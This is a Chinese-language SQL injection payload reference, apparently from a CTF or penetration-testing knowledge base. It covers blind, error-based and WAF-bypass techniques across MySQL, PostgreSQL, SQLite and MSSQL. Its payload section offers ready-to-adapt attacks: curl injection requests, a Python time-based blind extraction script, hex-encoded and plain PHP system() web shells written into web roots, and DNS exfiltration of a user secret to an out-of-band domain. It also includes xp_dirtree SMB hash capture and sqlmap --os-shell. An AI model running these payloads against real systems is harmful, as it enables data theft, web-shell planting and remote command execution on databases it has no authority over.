---
id: sqli-bypass-and-oob-payloads
title: "SQL 注入：报错、盲注、WAF 绕过与 OOB 外带"
category: 01-Web
subcategory: sqli
granularity: payload
summary: "MySQL/PostgreSQL/SQLite/MSSQL 盲注、报错、WAF 绕过与读写文件前提速查"
prerequisites:
  - "可控制拼接到 SQL 语句的输入位置；已确定 DBMS、驱动与版本"
  - "报错注入需 SQL 错误回显；OOB 需数据库主机可出网或可解析 DNS/SMB"
  - "文件读写需对应数据库权限、OS 权限及 secure_file_priv/open_basedir 等配置允许"
reliability: medium
tags: [sqli, mysql, postgresql, sqlite, mssql, blind-sqli, error-based-sqli, time-based-sqli, waf-bypass, oob, copy-program, xp-cmdshell, secure-file-priv, lo-import]
sources:
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/SQL Injection/MySQL Injection.md"
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/SQL Injection/PostgreSQL Injection.md"
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/SQL Injection/SQLite Injection.md"
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/SQL Injection/MSSQL Injection.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/sql-injection/mysql-injection/mysql-ssrf.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-web/sql-injection.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

先确认上下文是字符串、数字还是 `ORDER BY`/`LIMIT` 位置；四种 DBMS 的注释和拼接规则不同，`--` 在 MySQL 中通常需后跟空格或控制字符，`#` 仅 MySQL/MariaDB 常用。

| DBMS | 版本/识别指纹 | 报错带出 | 时间盲注 | 文件/命令前提 |
|---|---|---|---|---|
| MySQL/MariaDB | `@@version`；`information_schema`（MySQL 5+）；`version()` | `EXTRACTVALUE`/`UPDATEXML`（5.1+，8.0 已弃用但常可用）、`CAST` | `IF(cond,SLEEP(2),0)`、`BENCHMARK` | `LOAD_FILE`/`INTO OUTFILE` 需 `FILE` 权限且受 `secure_file_priv` 约束；UDF 还需可写 `plugin_dir`、可注册函数 |
| PostgreSQL | `version()`；`pg_sleep`；`::int` 强转 | `CAST(... AS NUMERIC)`、`query_to_xml` 数据转错误 | `CASE WHEN ... THEN pg_sleep(2) END` | `pg_read_file` 需 superuser 或 `pg_read_server_files`；`COPY ... PROGRAM` 需 9.3+ 且 superuser/`pg_execute_server_program` |
| SQLite | `sqlite_version()`；`sqlite_master`/`sqlite_schema` | `CASE WHEN ... THEN 1 ELSE json('') END`（需 JSON1 可用）；`load_extension(1)` 仅在启用扩展时 | 无内建 `SLEEP`，可用 `randomblob()` 作 CPU 时间 oracle | `ATTACH DATABASE` 可写新文件但带 SQLite 文件头；`load_extension` 默认关闭，`writefile()` 非标准核心函数 |
| MSSQL | `@@version`；`DB_NAME()`；`SERVERPROPERTY('productversion')` | `CONVERT(INT,(SELECT ...))`、`CAST` | `IF(cond) WAITFOR DELAY '0:0:2'` | `xp_cmdshell` 自 2005 起默认关闭，启用需 sysadmin；`OPENROWSET(BULK ...)` 需 bulk 管理权限 |

| DBMS | 条件/布尔 | 时间 | 字符串截取与比较 |
|---|---|---|---|
| MySQL | `IF(cond,1,0)`、`AND`/`OR`、`CASE` | `IF(cond,SLEEP(2),0)` | `SUBSTR/SUBSTRING/MID`；比较时用 `BINARY` 或 `HEX()` 避免大小写不敏感排序规则吞掉差异 |
| PostgreSQL | `CASE WHEN cond THEN ...`、`::boolean` | `pg_sleep(2)` | `SUBSTR/SUBSTRING(... FROM ... FOR ...)`；`CAST(... AS INT)` 用于报错 |
| SQLite | `CASE WHEN cond THEN ...`、`AND`/`OR`；Boolean 与文本/整数比较规则需以实际版本为准 | `LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(N/2))))` | `SUBSTR/SUBSTRING`；可用 `HEX()`、`CAST(... AS INTEGER)` |
| MSSQL | `IF cond`、`AND`/`OR`、`CASE WHEN` | `WAITFOR DELAY '0:0:2'` | `SUBSTRING`、`LEN`、`ASCII`、`UNICODE` |

补充判据：`information_schema.tables`、`mysql.innodb_table_stats`、`pg_tables`、`sqlite_master`、`syscolumns` 可用来判断库型；数据库错误文本、驱动异常和 HTTP 状态差异只能证明“有注入面”，不能替代对权限和版本的实际查询。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

- 堆叠查询不是 SQL 注入的默认能力：MySQL 的 `mysqli_query` 单次调用通常不执行多语句，PDO 需开启多语句选项；PostgreSQL 驱动、MSSQL 往往允许 `;`，SQLite 取决于封装。逐目标验证，不能把 `OUTFILE`/`COPY PROGRAM` 当成已成立。
- 报错注入依赖“错误文本可见”；`EXTRACTVALUE`/`UPDATEXML` 的 XPath 错误常截断在约 32 字节，按 `LIMIT offset,1` 配合 `SUBSTR` 分块，不能一次带出长数据。
- 布尔盲注要做基线：同一条件下重复请求，使用 `ASCII(SUBSTR(...))` 二分；处理大小写和 collation。时间盲注需先测网络抖动，延时窗口取显著大于抖动值。
- MySQL 文件操作：`LOAD_FILE(path)` 需要 `FILE` 权限、绝对路径、mysqld 的 OS 读权限，且路径受 `@@global.secure_file_priv` 限制；为 `NULL` 时导入/导出被禁用，为空串时不限制路径，为目录时只能在该目录内操作。
- `INTO OUTFILE` 不能覆盖已存在文件，且会把列值按分隔符写出；写单行二进制/Web Shell 用 `INTO DUMPFILE`（同样通常要求文件不存在），目标目录必须可写。写 PHP Shell 还要求 Web 根目录映射并执行 PHP 权限。
- MySQL UDF 路线另需 `plugin_dir` 可写、架构匹配的 `.so` 且账户可注册函数；现代 MySQL 还涉及 `mysql.func` 写权限。仅拿到 `FILE` 不等于能执行系统命令。
- PostgreSQL 读文件需要超级用户或相应预定义角色；`COPY ... FROM/TO PROGRAM` 自 9.3 起可用，但命令在数据库主机执行，必须有程序权限和 OS 侧二进制。`lo_import`/`lo_export` 也按超级用户权限判断。
- SQLite 默认无任意文件读写和网络栈；`ATTACH DATABASE` 写出的文件前会有 `SQLite format 3\0` 头，PHP 解释器会忽略 `<?php` 之前的二进制并执行后面的标签；这要求目标使用 PHP、目录可写且文件名/路径可控。SQLite 无标准 `SLEEP`，时间注入不稳定时退回布尔或错误 oracle。
- MSSQL `xp_cmdshell` 默认关闭，启用需 `sp_configure 'show advanced options',1; RECONFIGURE;` 与 `sp_configure 'xp_cmdshell',1; RECONFIGURE;`，且账户为 sysadmin；`xp_dirtree` 的 UNC 路径只证明 SMB/Windows 出网或 NTLM 泄漏，不等于命令回显。
- WAF 绕过按层验证：大小写、内联注释/空白替换、`/*!50000UNION*/` 条件注释、字符串拼接（MySQL `0x...`/`CHAR()`、PostgreSQL `CHR()||`、`$$...$$`、SQLite `CHAR()`）；GBK 宽字节仅在应用执行 `addslashes` 风格转义且连接字符集为 GBK/GB2312 时考虑 `%df%5c` 吞反斜杠。编码后的二次解码差异要用原始请求复现。
- OOB 是最后手段：MySQL 的 UNC/DNS 通常依赖 Windows 主机且 `LOAD_FILE` 可解析 UNC；PostgreSQL 可用 `COPY PROGRAM` 调 `nslookup`；MSSQL 可用 `xp_dirtree`/审计函数触发 SMB 或 DNS；若出网被禁或数据库在 Linux，转而做时间/布尔。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```bash
# 通用请求模板：TARGET、参数名、版本字符和延时按目标替换
curl -sG 'http://TARGET/item' --data-urlencode "id=1 AND IF(ASCII(SUBSTRING((SELECT version()),1,1))>55,SLEEP(2),0)-- -"
curl -sG 'http://TARGET/item' --data-urlencode "id=1 AND 1=CAST((SELECT version()) AS INT)--"
curl -sG 'http://TARGET/item' --data-urlencode "id=1; IF(1=1) WAITFOR DELAY '0:0:2'--"
curl -sG 'http://TARGET/item' --data-urlencode "id=1 AND CASE WHEN 1=1 THEN 1 ELSE json('') END--"
```

```python
# MySQL 时间盲注二分提取；换库时替换 hit() 内的条件表达式
import requests, time
URL = "http://TARGET/item"
PARAM = "id"
def hit(cond):
    payload = f"1 AND IF(({cond}),SLEEP(1),0)-- "
    t0 = time.perf_counter()
    requests.get(URL, params={PARAM: payload}, timeout=10)
    return time.perf_counter() - t0 > 0.8
def extract(expr, length=32):
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if hit(f"ASCII(SUBSTR(({expr}),{pos},1))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
    return out
print(extract("SELECT version()"))
```

```sql
-- MySQL：先确认权限/路径；DUMPFILE 写单行十六进制内容，目标文件必须不存在
SELECT @@global.secure_file_priv, @@plugin_dir;
SELECT 0x3c3f7068702073797374656d28245f4745545b30615d293b203f3e
  INTO DUMPFILE '/var/www/html/u_7f3a.php';
-- MySQL Windows OOB/DNS：secret 为可返回标量的子查询；每块 24 字节，改 offset 继续
SELECT LOAD_FILE(CONCAT('\\\\',
  LOWER(HEX(SUBSTRING(CAST((SELECT secret FROM app.users LIMIT 1) AS BINARY),1,24))),
  '.OAST_DOMAIN\\x'));
-- PostgreSQL：程序执行需 superuser 或 pg_execute_server_program
COPY (SELECT '') TO PROGRAM 'nslookup OAST_DOMAIN';
-- MSSQL：Windows SMB 回调/哈希捕获，不要求命令回显
EXEC master..xp_dirtree '\\OAST_IP\share';
-- SQLite：仅在已有堆叠写权限、PHP 可写目录时尝试；文件头会保留
ATTACH DATABASE '/var/www/html/s_7f3a.php' AS s;
CREATE TABLE s.t (d text);
INSERT INTO s.t VALUES ('<?php system($_GET["c"]);?>');
```

```bash
# MySQL UDF 路线：Gopherus/sqlmap 只负责生成或投递，先确认 plugin_dir、架构和注册权限
sqlmap -u 'http://TARGET/item?id=1' --batch --os-shell
# PostgreSQL 角色自检（在注入上下文返回布尔即可）
SELECT current_setting('is_superuser');
SELECT usesuper FROM pg_user WHERE usename = CURRENT_USER;
# MSSQL 权限自检
SELECT IS_SRVROLEMEMBER('sysadmin'); SELECT * FROM fn_my_permissions(NULL,'SERVER');
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 翻车现象 | 根因 | 直接修法 |
|---|---|---|
| 有注入但报错注入全无回显 | 应用只返回统一错误页、WAF 清掉错误文本或错误被日志吞掉 | 改用布尔/时间盲注；先验证 `SLEEP`/`pg_sleep`/`WAITFOR` 是否能造成稳定时延 |
| MySQL 写文件报错 `secure-file-priv`、`file exists` 或无权限 | 路径不在允许目录、文件已存在、账户无 `FILE` 或 mysqld 对目标目录无写权限 | 先查 `@@global.secure_file_priv` 和 `SHOW GRANTS`；换允许目录与唯一文件名；不要把默认路径当通用路径 |
| SQLite 时间注入时快时慢、误判严重 | SQLite 无内建 sleep，`randomblob` 受 CPU 和数据量影响 | 降低为布尔/错误 oracle；用 `json('')`/`load_extension(1)` 前先确认扩展是否开启 |
| PostgreSQL/MSSQL 能读数据但写不了文件/执行不了命令 | 数据库角色权限不足、`COPY PROGRAM` 被禁、`xp_cmdshell` 未启用或 OS 拒绝出网 | 查角色/服务器权限；PostgreSQL 优先 `pg_read_file`/`COPY PROGRAM` 权限检查，MSSQL 查 `sysadmin` 与 `xp_cmdshell` 配置 |
| OOB 无 DNS/SMB 回调 | 数据库在 Linux、出网被防火墙阻断、`secure_file_priv=NULL`，或只支持 TCP 不支持 DNS 解析 | 用时间/布尔替代；检查数据库主机 OS 与 egress；MySQL 不要仅凭 `LOAD_FILE` 失败就排除 SSRF/XSPA |
